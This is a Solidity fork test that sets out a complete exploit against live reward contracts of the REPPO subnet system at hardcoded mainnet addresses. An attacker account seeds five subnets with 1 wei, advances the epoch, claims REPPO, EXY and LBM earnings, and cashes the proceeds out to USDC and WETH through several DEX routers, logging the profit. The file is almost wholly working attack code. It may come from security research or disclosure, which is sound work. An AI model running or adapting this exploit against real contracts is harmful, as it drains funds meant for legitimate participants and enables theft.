// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface Vm {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function deal(address, uint256) external;
    function warp(uint256) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address,address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IWETH is IERC20 { function deposit() external payable; function withdraw(uint256) external; }
interface IVeReppo { function currentEpoch() external view returns (uint256); function epochEnd(uint256) external view returns (uint256); }
interface IPodManagerV2 {
    function seedREPPOEmissionsExternal(uint256,uint256) external;
    function getTotalSubnetExternalREPPOContributions(uint256,uint256) external view returns (uint256);
}
interface ISubnetManager {
    function claimReppoEarnings(uint256,uint256) external;
    function claimPrimaryTokenEarnings(uint256,uint256) external;
    function getSeedingEnabled(uint256) external view returns (bool);
}
interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata p) external payable returns (uint256 amountOut);
}
interface IAeroRouter {
    struct Route { address from; address to; bool stable; address factory; }
    function swapExactTokensForTokens(uint256,uint256,Route[] calldata,address,uint256) external returns (uint256[] memory);
}
interface IUniV2Router {
    function swapExactTokensForTokens(uint256,uint256,address[] calldata,address,uint256) external returns (uint256[] memory);
}

contract ReppoFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant VE = 0x0EFBE19Cb7B07D934D01990a8989E9CaA98b9009;
    address constant PM = 0x5C563f853eb4db33005A5C1aD9290e8560254A80;
    address constant SM = 0x2629A8083065938B533b117704935D727270eE7A;
    address constant REPPO = 0xFf8104251E7761163faC3211eF5583FB3F8583d6;
    address constant EXY = 0xA35Cd1e7e0411986FDfb1E4E0f76741DaF66b075;
    address constant LBM = 0x15B15FA54b629C634958E8BD639b2fc8af654974;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant SWAPROUTER = 0x2626664c2603336E57B271c5C0b26F421741e481;
    address constant AERO_ROUTER = 0xcF77a3Ba9A5CA399B7c97c74d54e5b1Beb874E43;
    address constant AERO_FACTORY = 0x420DD381b31aEf6683db6B902084cB0FFECe40Da;
    address constant UNIV2_ROUTER = 0x4752ba5DBc23f44D87826276BF6Fd6b1C372aD24;
    address attacker = address(0xA77AC4);
    event log_named_uint(string key, uint256 val);

    function test_freshExploitAndExit() public {
        vm.deal(attacker, 0.01 ether);
        uint256 ethStart = attacker.balance;
        // acquire REPPO with 0.000001 ETH via WETH
        vm.startPrank(attacker);
        IWETH(WETH).deposit{value: 1e12}();
        IERC20(WETH).approve(SWAPROUTER, type(uint256).max);
        uint256 out = ISwapRouter02(SWAPROUTER).exactInputSingle(
            ISwapRouter02.ExactInputSingleParams(WETH, REPPO, 10000, attacker, 1e12, 1, 0)
        );
        // seed all 5 earnings subnets with 1 wei
        IERC20(REPPO).approve(PM, type(uint256).max);
        uint256[5] memory sids = [uint256(13),17,18,21,22];
        for (uint256 i=0;i<5;i++) {
            require(ISubnetManager(SM).getSeedingEnabled(sids[i]), "seeding disabled");
            IPodManagerV2(PM).seedREPPOEmissionsExternal(sids[i], 1);
        }
        vm.stopPrank();
        uint256 epoch = IVeReppo(VE).currentEpoch();
        emit log_named_uint("epoch", epoch);
        emit log_named_uint("reppo_bought", out);
        vm.warp(IVeReppo(VE).epochEnd(epoch) + 1);
        require(IVeReppo(VE).currentEpoch() == epoch + 1, "epoch not advanced");

        uint256 rBefore = IERC20(REPPO).balanceOf(attacker);
        uint256 eBefore = IERC20(EXY).balanceOf(attacker);
        uint256 lBefore = IERC20(LBM).balanceOf(attacker);
        vm.startPrank(attacker);
        ISubnetManager(SM).claimReppoEarnings(13, epoch);
        ISubnetManager(SM).claimReppoEarnings(17, epoch);
        ISubnetManager(SM).claimReppoEarnings(18, epoch);
        ISubnetManager(SM).claimPrimaryTokenEarnings(21, epoch);
        ISubnetManager(SM).claimPrimaryTokenEarnings(22, epoch);
        vm.stopPrank();
        uint256 rGain = IERC20(REPPO).balanceOf(attacker) - rBefore;
        uint256 eGain = IERC20(EXY).balanceOf(attacker) - eBefore;
        uint256 lGain = IERC20(LBM).balanceOf(attacker) - lBefore;
        emit log_named_uint("reppo_gain", rGain);
        emit log_named_uint("exy_gain", eGain);
        emit log_named_uint("lbm_gain", lGain);

        // exits
        vm.startPrank(attacker);
        IERC20(REPPO).approve(SWAPROUTER, type(uint256).max);
        uint256 usdcFromReppo = ISwapRouter02(SWAPROUTER).exactInputSingle(
            ISwapRouter02.ExactInputSingleParams(REPPO, USDC, 3000, attacker, IERC20(REPPO).balanceOf(attacker), 0, 0)
        );
        IERC20(EXY).approve(AERO_ROUTER, type(uint256).max);
        IAeroRouter.Route[] memory routes = new IAeroRouter.Route[](1);
        routes[0] = IAeroRouter.Route(EXY, WETH, false, AERO_FACTORY);
        uint256[] memory exyOut = IAeroRouter(AERO_ROUTER).swapExactTokensForTokens(
            IERC20(EXY).balanceOf(attacker), 0, routes, attacker, type(uint256).max
        );
        IERC20(LBM).approve(UNIV2_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = LBM; path[1] = USDC;
        uint256[] memory lbmOut = IUniV2Router(UNIV2_ROUTER).swapExactTokensForTokens(
            IERC20(LBM).balanceOf(attacker), 0, path, attacker, type(uint256).max
        );
        vm.stopPrank();
        uint256 wethFromExy = exyOut[1];
        vm.startPrank(attacker);
        IERC20(WETH).approve(SWAPROUTER, type(uint256).max);
        uint256 usdcFromWeth = ISwapRouter02(SWAPROUTER).exactInputSingle(
            ISwapRouter02.ExactInputSingleParams(WETH, USDC, 500, attacker, IERC20(WETH).balanceOf(attacker), 0, 0)
        );
        vm.stopPrank();
        emit log_named_uint("usdc_from_reppo", usdcFromReppo);
        emit log_named_uint("weth_from_exy", wethFromExy);
        emit log_named_uint("usdc_from_lbm", lbmOut[1]);
        emit log_named_uint("usdc_from_weth", usdcFromWeth);
        emit log_named_uint("usdc_final", IERC20(USDC).balanceOf(attacker));
        emit log_named_uint("weth_final", IERC20(WETH).balanceOf(attacker));
        emit log_named_uint("eth_left", attacker.balance);
        emit log_named_uint("eth_spent", ethStart - attacker.balance);
    }
}
